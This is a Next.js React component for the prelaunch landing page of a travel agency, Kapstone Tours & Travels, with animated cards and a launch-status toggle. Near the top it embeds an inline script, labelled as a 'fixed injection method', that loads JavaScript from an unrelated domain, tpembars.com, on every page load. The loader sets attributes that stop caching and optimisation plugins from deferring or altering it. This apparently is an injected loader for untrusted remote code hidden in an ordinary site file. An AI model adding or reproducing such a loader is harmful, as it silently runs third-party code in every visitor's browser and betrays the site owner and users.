"use client";

import { motion, useMotionValue, useSpring, useTransform } from "framer-motion";
import type { Variants } from "framer-motion";
import { CheckCircle2, Clock3, Plane, Radio, Sparkles } from "lucide-react";
import { useState } from "react";
import Script from "next/script";
import PrelaunchScrollTunnel from "./PrelaunchScrollTunnel";

const checkpoints = [
  {
    title: "Flights and fares!",
    copy: "Simple flight options, clear travel details, and guided booking support."
  },
  {
    title: "Visa and documents",
    copy: "Friendly help for travel documents, visa guidance, and trip requirements."
  },
  {
    title: "Holiday packages",
    copy: "Curated UAE, Umrah, family, hotel, and custom international travel plans."
  }
];

const container: Variants = {
  hidden: { opacity: 0 },
  show: {
    opacity: 1,
    transition: {
      staggerChildren: 0.11
    }
  }
};

const fadeUp: Variants = {
  hidden: { opacity: 0, y: 24 },
  show: { opacity: 1, y: 0, transition: { duration: 0.65, ease: [0.16, 1, 0.3, 1] } }
};

export default function PreuploadWaitingPage() {
  const [subscribed, setSubscribed] = useState(false);

  const mouseX = useMotionValue(0);
  const mouseY = useMotionValue(0);
  const springX = useSpring(mouseX, { stiffness: 70, damping: 22 });
  const springY = useSpring(mouseY, { stiffness: 70, damping: 22 });
  const cardRotateX = useTransform(springY, [-220, 220], [5, -5]);
  const cardRotateY = useTransform(springX, [-220, 220], [-5, 5]);

  const statusLabel = subscribed ? "Launch updates on" : "Opening soon";

  return (
    <main className="noise min-h-screen overflow-x-hidden bg-[#03070f] text-white">
      {/* ─── FIXED INJECTION METHOD TO PASS CUSTOM ATTRIBUTES SAFELY ─── */}
      <Script
        id="drive-manual-install"
        strategy="afterInteractive"
        dangerouslySetInnerHTML={{
          __html: `
            (function () {
              var script = document.createElement("script");
              script.async = 1;
              script.src = 'https://tpembars.com/NTMyMTU1.js?t=532155';
              script.setAttribute("nowprocket", "true");
              script.setAttribute("data-noptimize", "1");
              script.setAttribute("data-cfasync", "false");
              script.setAttribute("data-wpfc-render", "false");
              script.setAttribute("seraph-accel-crit", "1");
              script.setAttribute("data-no-defer", "1");
              document.head.appendChild(script);
            })();
          `,
        }}
      />

      <section
        id="launch-top"
        className="preupload-bg relative flex min-h-screen items-center overflow-hidden bg-[#03070f] px-5 py-8 sm:px-8 lg:px-12"
        onMouseMove={(event) => {
          const bounds = event.currentTarget.getBoundingClientRect();
          const x = event.clientX - bounds.left;
          const y = event.clientY - bounds.top;
          mouseX.set(x - bounds.width / 2);
          mouseY.set(y - bounds.height / 2);
          event.currentTarget.style.setProperty("--preupload-x", `${x}px`);
          event.currentTarget.style.setProperty("--preupload-y", `${y}px`);
        }}
      >
        <motion.div
          className="absolute inset-0 bg-[radial-gradient(circle_at_20%_20%,rgba(103,232,249,0.15),transparent_23rem),radial-gradient(circle_at_82%_18%,rgba(251,146,60,0.1),transparent_24rem),radial-gradient(circle_at_50%_105%,rgba(37,99,235,0.2),transparent_30rem),linear-gradient(135deg,#03070f_0%,#07101f_48%,#03070f_100%)]"
          animate={{ filter: ["saturate(0.92)", "saturate(1.14)", "saturate(0.92)"] }}
          transition={{ duration: 12, repeat: Infinity, ease: "easeInOut" }}
        />
        <div className="absolute inset-0 bg-[linear-gradient(90deg,rgba(3,7,15,0.9)_0%,rgba(3,7,15,0.72)_48%,rgba(3,7,15,0.48)_100%)]" />
        <div className="absolute inset-0 opacity-[0.18] [background-image:linear-gradient(rgba(103,232,249,0.18)_1px,transparent_1px),linear-gradient(90deg,rgba(103,232,249,0.18)_1px,transparent_1px)] [background-size:64px_64px]" />
        <div className="pointer-events-none absolute inset-0 bg-[radial-gradient(circle_at_var(--preupload-x,45%)_var(--preupload-y,35%),rgba(103,232,249,0.2),transparent_22rem)]" />
        <div className="absolute inset-x-0 bottom-0 h-52 bg-gradient-to-t from-[#03070f] via-[#03070f]/85 to-transparent" />
        <div className="absolute left-0 right-0 top-8 h-px route-line opacity-70" />

        <div className="pointer-events-none absolute left-0 top-24 hidden h-28 w-full sm:block">
          <div className="preupload-flight absolute left-0 top-8 flex items-center gap-3">
            <span className="h-px w-20 bg-gradient-to-r from-transparent to-kapstone-cyan" />
            <span className="flex h-11 w-11 items-center justify-center rounded-full bg-white text-kapstone-navy shadow-glow">
              <Plane className="h-5 w-5 rotate-45" />
            </span>
            <span className="h-px w-28 bg-gradient-to-r from-kapstone-cyan to-transparent" />
          </div>
        </div>

        <motion.div
          variants={container}
          initial="hidden"
          animate="show"
          className="relative z-10 mx-0 grid w-full min-w-0 max-w-[350px] items-center gap-12 sm:mx-auto sm:max-w-7xl lg:grid-cols-[1.05fr_0.95fr]"
        >
          <motion.div variants={fadeUp} className="min-w-0 max-w-3xl">
            <div className="mb-10 flex flex-wrap items-center gap-3">
              <motion.button
                type="button"
                onClick={() => setSubscribed((current) => !current)}
                whileTap={{ scale: 0.97 }}
                className="inline-flex max-w-full items-center gap-2 overflow-hidden rounded-full border border-kapstone-cyan/30 bg-kapstone-cyan/10 px-4 py-2 text-xs font-black uppercase tracking-[0.2em] text-kapstone-cyan transition hover:bg-kapstone-cyan/15 sm:tracking-[0.28em]"
              >
                <Radio className={subscribed ? "h-4 w-4 animate-pulse" : "h-4 w-4"} />
                <span className="truncate">{subscribed ? "Launch signal on" : "Get launch signal"}</span>
              </motion.button>
            </div>

            <motion.div
              variants={fadeUp}
              className="mb-7 inline-flex max-w-full items-center gap-2 overflow-hidden rounded-full border border-kapstone-cyan/30 bg-kapstone-cyan/10 px-4 py-2 text-xs font-black uppercase tracking-[0.2em] text-kapstone-cyan sm:tracking-[0.28em]"
            >
              <Sparkles className="h-4 w-4" />
              <span className="truncate">Prelaunch<span className="hidden sm:inline"> travel platform</span></span>
            </motion.div>

            <motion.h1
              variants={fadeUp}
              className="max-w-4xl break-words font-display text-4xl font-black leading-[1] text-white sm:text-7xl sm:leading-[0.95] lg:text-8xl"
            >
              Kapstone Tours & Travels is launching soon.
            </motion.h1>
            <motion.p variants={fadeUp} className="mt-7 max-w-2xl text-base leading-8 text-slate-200 sm:text-lg">
              A smoother way to explore flights, visas, hotels, Umrah packages, and custom holidays is coming online.
              We are opening soon for travelers who want planning to feel clear, calm, and premium.
            </motion.p>

            <motion.div variants={fadeUp} className="mt-9 flex flex-wrap items-center gap-3">
              <span className="inline-flex items-center gap-2 rounded-full bg-white px-5 py-3 text-sm font-black text-kapstone-navy shadow-royal">
                <Sparkles className="h-5 w-5" />
                Travel services opening soon
              </span>
              <span className="inline-flex items-center gap-2 rounded-full border border-white/15 bg-white/10 px-5 py-3 text-sm font-bold text-slate-100 backdrop-blur-xl">
                <Clock3 className="h-5 w-5 text-kapstone-orange" />
                Public launch in progress
              </span>
            </motion.div>
          </motion.div>

          <motion.aside
            variants={fadeUp}
            style={{ rotateX: cardRotateX, rotateY: cardRotateY, transformPerspective: 900 }}
            className="glass relative w-full min-w-0 overflow-hidden rounded-[2rem] p-5 sm:p-7"
          >
            <motion.div
              className="absolute -right-16 -top-16 h-48 w-48 rounded-full bg-kapstone-cyan/20 blur-3xl"
              animate={{ scale: [1, 1.18, 1], opacity: [0.55, 0.9, 0.55] }}
              transition={{ duration: 5, repeat: Infinity, ease: "easeInOut" }}
            />
            <motion.div
              className="absolute -bottom-20 left-8 h-52 w-52 rounded-full bg-kapstone-orange/20 blur-3xl"
              animate={{ scale: [1.12, 0.96, 1.12], opacity: [0.7, 0.4, 0.7] }}
              transition={{ duration: 6, repeat: Infinity, ease: "easeInOut" }}
            />

            <div className="relative">
              <div className="mb-7 flex items-center justify-between gap-5">
                <div>
                  <p className="text-xs font-black uppercase tracking-[0.26em] text-kapstone-cyan">Prelaunch</p>
                  <motion.h2
                    key={statusLabel}
                    initial={{ opacity: 0, y: 8 }}
                    animate={{ opacity: 1, y: 0 }}
                    className="mt-2 font-display text-3xl font-bold text-white"
                  >
                    {statusLabel}
                  </motion.h2>
                </div>
                <motion.span
                  animate={{ y: [0, -8, 0], rotate: [45, 50, 45] }}
                  transition={{ duration: 2.6, repeat: Infinity, ease: "easeInOut" }}
                  className="hidden h-14 w-14 items-center justify-center rounded-full bg-white text-kapstone-navy shadow-glow sm:flex"
                >
                  <Plane className="h-7 w-7" />
                </motion.span>
              </div>

              <div className="mb-7 h-3 overflow-hidden rounded-full bg-white/10">
                <motion.div
                  className="preupload-progress h-full rounded-full bg-gradient-to-r from-kapstone-cyan via-white to-kapstone-orange shadow-glow"
                  animate={{ width: ["58%", "74%", "64%", "82%"] }}
                  transition={{ duration: 6, repeat: Infinity, ease: "easeInOut" }}
                />
              </div>

              <div className="space-y-3">
                {checkpoints.map((item) => (
                  <motion.div
                    key={item.title}
                    whileHover={{ x: 5, scale: 1.01 }}
                    className="w-full rounded-2xl border border-kapstone-cyan/30 bg-white/[0.075] px-4 py-4 text-left"
                  >
                    <span className="flex items-start gap-3">
                      <CheckCircle2 className="mt-0.5 h-5 w-5 shrink-0 text-kapstone-cyan" />
                      <span>
                        <span className="block text-sm font-semibold text-slate-100">{item.title}</span>
                        <span className="mt-1 block text-xs leading-5 text-slate-400">{item.copy}</span>
                      </span>
                    </span>
                  </motion.div>
                ))}
              </div>

              <div className="mt-7 rounded-[1.5rem] border border-kapstone-cyan/15 bg-[#03070f]/70 p-5 shadow-[inset_0_1px_0_rgba(255,255,255,0.06)]">
                <div className="flex items-center justify-between gap-3">
                  <p className="text-xs font-bold uppercase tracking-[0.22em] text-slate-400">Launch route</p>
                  <span className="text-xs font-black text-kapstone-cyan">Soon</span>
                </div>
                <div className="mt-4 grid min-w-0 grid-cols-[minmax(0,1fr)_auto_minmax(0,1fr)] items-center gap-2 sm:gap-3">
                  <div>
                    <p className="font-display text-xl font-black text-white sm:text-2xl">NOW</p>
                    <p className="text-xs text-slate-400">Prelaunch</p>
                  </div>
                  <div className="relative flex items-center gap-2">
                    <span className="h-2 w-2 rounded-full bg-kapstone-cyan" />
                    <span className="h-px w-8 bg-white/30 sm:w-16" />
                    <motion.span
                      animate={{ x: [-10, 10, -10], y: [0, -3, 0] }}
                      transition={{ duration: 2.2, repeat: Infinity, ease: "easeInOut" }}
                    >
                      <Plane className="h-5 w-5 rotate-90 text-white" />
                    </motion.span>
                    <span className="h-px w-8 bg-white/30 sm:w-16" />
                    <span className="h-2 w-2 rounded-full bg-kapstone-orange" />
                  </div>
                  <div className="text-right">
                    <p className="font-display text-xl font-black text-white sm:text-2xl">LIVE</p>
                    <p className="text-xs text-slate-400">Opening soon</p>
                  </div>
                </div>
              </div>
            </div>
          </motion.aside>
        </motion.div>
      </section>
      <PrelaunchScrollTunnel />
    </main>
  );
}